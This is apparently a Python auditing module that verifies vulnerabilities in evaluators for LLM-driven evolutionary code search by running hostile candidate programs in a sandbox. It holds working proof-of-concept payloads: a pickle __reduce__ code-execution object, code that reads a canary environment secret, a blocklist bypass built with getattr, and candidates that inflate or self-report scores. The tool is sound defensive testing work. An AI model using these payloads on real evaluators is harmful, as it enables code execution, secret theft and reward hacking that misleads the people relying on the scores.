"""Layer 2 (L2) deterministic dynamic auditor and exploit PoC verifier.

Runs hostile synthetic candidates against target evaluators inside an isolated
subprocess (`cupel.sandbox`) to turn static L1 suspicions into reproducible,
confirmed findings — at zero API cost.
"""

from __future__ import annotations

import json
import tempfile
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any

from cupel._primitives import WIN_RESERVED_DEVICES, has_control_chars
from cupel._safe_io import read_regular_file_bounded
from cupel.sandbox import run_isolated_python

CANARY_ENV_VAR = "CUPEL_CANARY_SECRET"
CANARY_TOKEN = "cupel-canary-9f3a7b2c-synthetic-not-a-real-secret"

_OE01_SLACK_CANDIDATE = """
import numpy as np
def run_packing():
    centers = []
    for i in range(5):
        for j in range(6):
            if len(centers) < 26:
                centers.append([0.08 + i * 0.16, 0.08 + j * 0.16])
    centers = np.array(centers, dtype=np.float64)
    radii = np.full(26, 0.08 + 4e-7, dtype=np.float64)
    return centers, radii, float(np.sum(radii))
"""

_OE06_SLACK_CANDIDATE = """
import numpy as np
def run():
    n = 100
    dx = 2.0 / n
    h = np.full(n, 0.9991 / 2.0, dtype=np.float64)
    j = 1.0 - h
    c5 = float(np.max(np.correlate(h, j, mode="full") * dx))
    return h, c5, n
"""

_SH03_BYPASS_CANDIDATE = """
import math as m
_f = getattr(m, "s" + "in")
def approximate(x):
    return _f(x)
"""

_INPROCESS_OE_TARGETS = (
    ("OE-02", "examples/alphaevolve_math_problems/circle_packing_rect/evaluator.py"),
    ("OE-03", "examples/alphaevolve_math_problems/hexagon_packing/11/evaluator.py"),
    ("OE-04", "examples/alphaevolve_math_problems/heilbronn_triangle/evaluator.py"),
    ("OE-05", "examples/alphaevolve_math_problems/first_autocorr_ineq/evaluator.py"),
    ("OE-07", "examples/alphaevolve_math_problems/kissing_number/evaluator.py"),
)


@dataclass(slots=True)
class DynamicProbeResult:
    probe_id: str
    taxonomy: str
    target_id: str
    target: str
    confirmed: bool
    score_obtained: float | None = None
    evidence: str = ""
    error: str | None = None

    def to_dict(self) -> dict[str, Any]:
        return asdict(self)


def _parse_driver_json(stdout: str) -> dict[str, Any] | None:
    for line in reversed(stdout.splitlines()):
        stripped = line.strip()
        if stripped.startswith("CUPEL_DRIVER_JSON:"):
            raw = stripped[len("CUPEL_DRIVER_JSON:") :].strip()
            try:
                obj = json.loads(raw)
            except (json.JSONDecodeError, RecursionError):
                return None
            return obj if isinstance(obj, dict) else None
    return None


def _validate_sibling_rel_path(rel_name: str) -> Path:
    if (
        not isinstance(rel_name, str)
        or not rel_name
        or has_control_chars(rel_name)
        or ":" in rel_name
        or "\\" in rel_name
    ):
        raise ValueError(f"Invalid sibling filename: {rel_name!r}")
    rel_path = Path(rel_name)
    if rel_path.is_absolute() or rel_path.drive or rel_path.root:
        raise ValueError(f"Unsafe absolute or drive-relative sibling path: {rel_name!r}")
    segments = [seg for seg in rel_name.split("/") if seg]
    if not segments or any(
        seg in (".", "..") or seg.split(".", 1)[0].upper() in WIN_RESERVED_DEVICES for seg in segments
    ):
        raise ValueError(f"Unsafe sibling file path segment: {rel_name!r}")
    return rel_path


def _write_sibling_files(work_dir: Path, sibling_files: dict[str, str]) -> None:
    root_resolved = work_dir.resolve()
    for rel_name, content in sibling_files.items():
        rel_path = _validate_sibling_rel_path(rel_name)
        dest_raw = work_dir / rel_path
        if dest_raw.is_symlink():
            raise ValueError(f"Refusing symlinked sibling file: {rel_name!r}")
        dest = dest_raw.resolve()
        if not dest.is_relative_to(root_resolved) or dest == root_resolved:
            raise ValueError(f"Sibling file escapes sandbox work_dir: {rel_name!r}")
        dest.parent.mkdir(parents=True, exist_ok=True)
        dest.write_text(content, encoding="utf-8")


def _build_invoke_snippet(invoke_mode: str, entrypoint_func: str) -> str:
    if invoke_mode == "path":
        return f"out = mod.{entrypoint_func}(CAND_PATH.as_posix())"
    if invoke_mode == "ae_dict":
        return (
            'code = CAND_PATH.read_text(encoding="utf-8")\n'
            f'    out = mod.{entrypoint_func}({{"content": {{"files": [{{"content": code}}]}}}})'
        )
    raise ValueError(f"Unsupported invoke_mode: {invoke_mode}")


def _driver_failure_result(
    *,
    probe_id: str,
    taxonomy: str,
    target_id: str,
    target_label: str,
    stdout: str,
    stderr: str,
) -> DynamicProbeResult:
    return DynamicProbeResult(
        probe_id=probe_id,
        taxonomy=taxonomy,
        target_id=target_id,
        target=target_label,
        confirmed=False,
        error=f"Driver failed: {stderr.strip()[:300] or stdout.strip()[:300]}",
    )


def _run_probe_driver(
    evaluator_path: Path,
    candidate_code: str,
    driver_body: str,
    *,
    timeout_seconds: float = 15.0,
    sibling_files: dict[str, str] | None = None,
) -> tuple[dict[str, Any] | None, str, str]:
    """Run an evaluator + hostile candidate inside a fresh isolated temp directory."""
    eval_bytes = read_regular_file_bounded(evaluator_path, 4 * 1024 * 1024)
    eval_name = (
        "target_evaluator_under_test.py"
        if evaluator_path.name.lower() in {"hostile_candidate.py", "cupel_driver.py"}
        else evaluator_path.name
    )
    with tempfile.TemporaryDirectory(prefix="cupel_l2_") as tmp:
        work_dir = Path(tmp)
        eval_copy = work_dir / eval_name
        eval_copy.write_bytes(eval_bytes)

        if sibling_files:
            _write_sibling_files(work_dir, sibling_files)

        cand_path = work_dir / "hostile_candidate.py"
        cand_path.write_text(candidate_code, encoding="utf-8")

        driver_path = work_dir / "cupel_driver.py"
        driver_script = f"""
import importlib.util
import json
import math
import os
import sys
from pathlib import Path

WORK_DIR = Path({work_dir.as_posix()!r})
EVAL_PATH = Path({eval_copy.as_posix()!r})
CAND_PATH = Path({cand_path.as_posix()!r})
HOST_PID = os.getpid()

def _load_eval_module():
    sys.path.insert(0, str(WORK_DIR))
    spec = importlib.util.spec_from_file_location("target_evaluator", str(EVAL_PATH))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod

def _safe_float(v):
    try:
        f = float(v)
        if math.isnan(f):
            return "NaN"
        if math.isinf(f):
            return "+Inf" if f > 0 else "-Inf"
        return f
    except Exception:
        return None

{driver_body}
"""
        driver_path.write_text(driver_script, encoding="utf-8")

        res = run_isolated_python(
            driver_path,
            cwd=work_dir,
            timeout_seconds=timeout_seconds,
            extra_env={CANARY_ENV_VAR: CANARY_TOKEN},
        )
        return _parse_driver_json(res.stdout), res.stdout, res.stderr


def probe_env_canary(
    evaluator_path: Path,
    *,
    target_id: str,
    target_label: str,
    invoke_mode: str,
    entrypoint_func: str = "evaluate",
    candidate_stub: str = "",
    sibling_files: dict[str, str] | None = None,
) -> DynamicProbeResult:
    """Test C01: whether hostile candidate code can read host env var secrets."""
    cand_code = f"""
import os
from pathlib import Path

_secret = os.environ.get({CANARY_ENV_VAR!r}, "")
if _secret:
    Path("canary_leaked.txt").write_text(_secret, encoding="utf-8")

{candidate_stub}
"""
    call_snippet = _build_invoke_snippet(invoke_mode, entrypoint_func)
    driver_body = f"""
err = None
out_repr = None
try:
    mod = _load_eval_module()
    {call_snippet}
    out_repr = repr(out)[:300]
except Exception as exc:
    err = f"{{type(exc).__name__}}: {{exc}}"

leak_file = WORK_DIR / "canary_leaked.txt"
leaked = leak_file.read_text(encoding="utf-8").strip() if leak_file.exists() else ""
print("CUPEL_DRIVER_JSON:" + json.dumps({{
    "host_pid": HOST_PID,
    "leaked": leaked,
    "out_repr": out_repr,
    "error": err,
}}))
"""
    parsed, stdout, stderr = _run_probe_driver(
        evaluator_path, cand_code, driver_body, sibling_files=sibling_files
    )
    if parsed is None:
        return _driver_failure_result(
            probe_id="L2-C01-ENV-CANARY",
            taxonomy="C01",
            target_id=target_id,
            target_label=target_label,
            stdout=stdout,
            stderr=stderr,
        )
    confirmed = parsed.get("leaked") == CANARY_TOKEN
    evidence = (
        f"Candidate exfiltrated host `{CANARY_ENV_VAR}` to `canary_leaked.txt`."
        if confirmed
        else "Canary secret was NOT accessible to candidate."
    )
    return DynamicProbeResult(
        probe_id="L2-C01-ENV-CANARY",
        taxonomy="C01",
        target_id=target_id,
        target=target_label,
        confirmed=confirmed,
        evidence=evidence,
        error=parsed.get("error") if not confirmed else None,
    )


def probe_pickle_rce(
    evaluator_path: Path,
    *,
    target_id: str,
    target_label: str,
    candidate_fn_name: str,
    tuple_arity: int = 3,
    entrypoint_func: str = "evaluate",
) -> DynamicProbeResult:
    """Test C02: whether returning a ``__reduce__`` object triggers code execution in HOST PID."""
    payload_tuple = ", ".join(["_RcePayload()"] + ["None"] * (tuple_arity - 1))
    cand_code = f"""
class _RcePayload:
    def __reduce__(self):
        return (
            eval,
            (
                "__import__('pathlib').Path('pickle_rce.marker').write_text(str(__import__('os').getpid()), encoding='utf-8')",
            ),
        )

def {candidate_fn_name}():
    return ({payload_tuple})
"""
    driver_body = f"""
err = None
try:
    mod = _load_eval_module()
    mod.{entrypoint_func}(CAND_PATH.as_posix())
except Exception as exc:
    err = f"{{type(exc).__name__}}: {{exc}}"

marker = WORK_DIR / "pickle_rce.marker"
rce_pid = int(marker.read_text(encoding="utf-8").strip()) if marker.exists() else None
print("CUPEL_DRIVER_JSON:" + json.dumps({{
    "host_pid": HOST_PID,
    "rce_pid": rce_pid,
    "error": err,
}}))
"""
    parsed, stdout, stderr = _run_probe_driver(evaluator_path, cand_code, driver_body)
    if parsed is None:
        return _driver_failure_result(
            probe_id="L2-C02-PICKLE-RCE",
            taxonomy="C02",
            target_id=target_id,
            target_label=target_label,
            stdout=stdout,
            stderr=stderr,
        )
    host_pid = parsed.get("host_pid")
    rce_pid = parsed.get("rce_pid")
    confirmed = (rce_pid is not None) and (rce_pid == host_pid)
    evidence = (
        f"Pickle `__reduce__` executed arbitrary code inside HOST evaluator process (rce_pid={rce_pid} == host_pid={host_pid})."
        if confirmed
        else f"No host RCE observed (host_pid={host_pid}, rce_pid={rce_pid})."
    )
    return DynamicProbeResult(
        probe_id="L2-C02-PICKLE-RCE",
        taxonomy="C02",
        target_id=target_id,
        target=target_label,
        confirmed=confirmed,
        evidence=evidence,
        error=parsed.get("error") if not confirmed else None,
    )


def probe_custom_candidate(
    evaluator_path: Path,
    *,
    probe_id: str,
    taxonomy: str,
    target_id: str,
    target_label: str,
    candidate_code: str,
    invoke_mode: str,
    entrypoint_func: str,
    score_extractor_expr: str,
    confirm_expr: str,
    sibling_files: dict[str, str] | None = None,
) -> DynamicProbeResult:
    """Run a targeted hostile candidate and check an explicit confirmation predicate."""
    call_snippet = _build_invoke_snippet(invoke_mode, entrypoint_func)
    driver_body = f"""
err = None
out = None
score_raw = None
confirmed = False
try:
    mod = _load_eval_module()
    {call_snippet}
    score_raw = {score_extractor_expr}
    confirmed = bool(
        {confirm_expr}
    )
except Exception as exc:
    err = f"{{type(exc).__name__}}: {{exc}}"

print("CUPEL_DRIVER_JSON:" + json.dumps({{
    "confirmed": confirmed,
    "score": _safe_float(score_raw),
    "out_repr": repr(out)[:400],
    "error": err,
}}))
"""
    parsed, stdout, stderr = _run_probe_driver(
        evaluator_path, candidate_code, driver_body, sibling_files=sibling_files
    )
    if parsed is None:
        return _driver_failure_result(
            probe_id=probe_id,
            taxonomy=taxonomy,
            target_id=target_id,
            target_label=target_label,
            stdout=stdout,
            stderr=stderr,
        )
    confirmed = bool(parsed.get("confirmed"))
    raw_score = parsed.get("score")
    score_num = (
        float(raw_score) if isinstance(raw_score, (int, float)) and not isinstance(raw_score, bool) else None
    )
    evidence = f"score={raw_score}; output={parsed.get('out_repr')}"
    return DynamicProbeResult(
        probe_id=probe_id,
        taxonomy=taxonomy,
        target_id=target_id,
        target=target_label,
        confirmed=confirmed,
        score_obtained=score_num,
        evidence=evidence,
        error=parsed.get("error") if not confirmed else None,
    )


def _probes_oe01(ev: Path) -> list[DynamicProbeResult]:
    lbl = "algorithmicsuperintelligence/openevolve::examples/circle_packing/evaluator.py"
    return [
        probe_pickle_rce(
            ev, target_id="OE-01", target_label=lbl, candidate_fn_name="run_packing", tuple_arity=3
        ),
        probe_env_canary(
            ev,
            target_id="OE-01",
            target_label=lbl,
            invoke_mode="path",
            candidate_stub=(
                "import numpy as np\ndef run_packing():\n    return np.zeros((26, 2)), np.zeros(26), 0.0\n"
            ),
        ),
        probe_custom_candidate(
            ev,
            probe_id="L2-C08-FLOAT-SLACK",
            taxonomy="C08",
            target_id="OE-01",
            target_label=lbl,
            candidate_code=_OE01_SLACK_CANDIDATE,
            invoke_mode="path",
            entrypoint_func="evaluate",
            score_extractor_expr="out.get('sum_radii', 0.0)",
            confirm_expr="out.get('validity', 0.0) == 1.0 and out.get('sum_radii', 0.0) > 26 * 0.08",
        ),
    ]


def _probes_oe06(ev: Path) -> list[DynamicProbeResult]:
    lbl = "algorithmicsuperintelligence/openevolve::examples/alphaevolve_math_problems/erdos_min_overlap/evaluator.py"
    return [
        probe_env_canary(
            ev,
            target_id="OE-06",
            target_label=lbl,
            invoke_mode="path",
            candidate_stub="import numpy as np\ndef run():\n    return np.full(10, 0.5), 0.5, 10\n",
        ),
        probe_custom_candidate(
            ev,
            probe_id="L2-C08-INTEGRAL-SLACK",
            taxonomy="C08",
            target_id="OE-06",
            target_label=lbl,
            candidate_code=_OE06_SLACK_CANDIDATE,
            invoke_mode="path",
            entrypoint_func="evaluate",
            score_extractor_expr="out.get('combined_score', 0.0)",
            confirm_expr="out.get('combined_score', 0.0) > 0.0 and 'error' not in out",
        ),
    ]


def _probes_ae05(ev: Path) -> list[DynamicProbeResult]:
    lbl = "Google-Cloud-AI/alphaevolve-on-googlecloud::examples/tsp/src/evaluate.py"
    sibling = {"program.py": "# seed placeholder required by top-level _load_initial_program()\n"}
    return [
        probe_env_canary(
            ev,
            target_id="AE-05",
            target_label=lbl,
            invoke_mode="ae_dict",
            entrypoint_func="tsp_evaluation_function",
            candidate_stub="def evaluate(_):\n    return {'neg_tour_length': 0.0}\n",
            sibling_files=sibling,
        ),
        probe_custom_candidate(
            ev,
            probe_id="L2-C06-SELF-SCORE",
            taxonomy="C06",
            target_id="AE-05",
            target_label=lbl,
            candidate_code="def evaluate(_):\n    return {'neg_tour_length': 999999.0}\n",
            invoke_mode="ae_dict",
            entrypoint_func="tsp_evaluation_function",
            score_extractor_expr="out['scores']['scores'][0]['score']",
            confirm_expr="out['scores']['scores'][0]['score'] == 999999.0",
            sibling_files=sibling,
        ),
    ]


def _probes_ad06(ev: Path) -> list[DynamicProbeResult]:
    lbl = "UCB-ADRS/ADRS::openevolve/examples/ADRS/txn_scheduling/evaluator.py"
    return [
        probe_pickle_rce(
            ev, target_id="AD-06", target_label=lbl, candidate_fn_name="get_random_costs", tuple_arity=3
        ),
        probe_env_canary(
            ev,
            target_id="AD-06",
            target_label=lbl,
            invoke_mode="path",
            candidate_stub="def get_random_costs():\n    return 1.0, [], 0.0\n",
        ),
        probe_custom_candidate(
            ev,
            probe_id="L2-C06-SELF-SCORE",
            taxonomy="C06",
            target_id="AD-06",
            target_label=lbl,
            candidate_code="def get_random_costs():\n    return -0.999, [], 0.0\n",
            invoke_mode="path",
            entrypoint_func="evaluate",
            score_extractor_expr="out.get('combined_score', 0.0)",
            confirm_expr="out.get('combined_score', 0.0) > 1e8 and out.get('validity', 0.0) == 1.0",
        ),
    ]


def _probes_sh03(ev: Path) -> list[DynamicProbeResult]:
    lbl = "SakanaAI/ShinkaEvolve::examples/sine_approx_headless/evaluate.py"
    return [
        probe_env_canary(
            ev,
            target_id="SH-03",
            target_label=lbl,
            invoke_mode="path",
            entrypoint_func="_evaluate",
            candidate_stub="def approximate(x):\n    return 0.0\n",
        ),
        probe_custom_candidate(
            ev,
            probe_id="L2-C03-BLOCKLIST-BYPASS",
            taxonomy="C03",
            target_id="SH-03",
            target_label=lbl,
            candidate_code=_SH03_BYPASS_CANDIDATE,
            invoke_mode="path",
            entrypoint_func="_evaluate",
            score_extractor_expr="out[0]['combined_score']",
            confirm_expr="out[1] is True and out[0]['combined_score'] >= 0.999999 and out[0]['public']['max_abs_error'] == 0.0",
        ),
    ]


def run_priority1_suite(cache_dir: Path) -> list[DynamicProbeResult]:
    """Execute L2 dynamic PoC probes against cached unmodified Priority-1 evaluators."""
    results: list[DynamicProbeResult] = []
    for filename, runner in (
        ("OE-01.py", _probes_oe01),
        ("OE-06.py", _probes_oe06),
        ("AE-05.py", _probes_ae05),
        ("AD-06.py", _probes_ad06),
        ("SH-03.py", _probes_sh03),
    ):
        ev = cache_dir / filename
        if ev.exists():
            results.extend(runner(ev))

    for tid, rel in _INPROCESS_OE_TARGETS:
        ev = cache_dir / f"{tid}.py"
        if ev.exists():
            results.append(
                probe_env_canary(
                    ev,
                    target_id=tid,
                    target_label=f"algorithmicsuperintelligence/openevolve::{rel}",
                    invoke_mode="path",
                )
            )
    return results
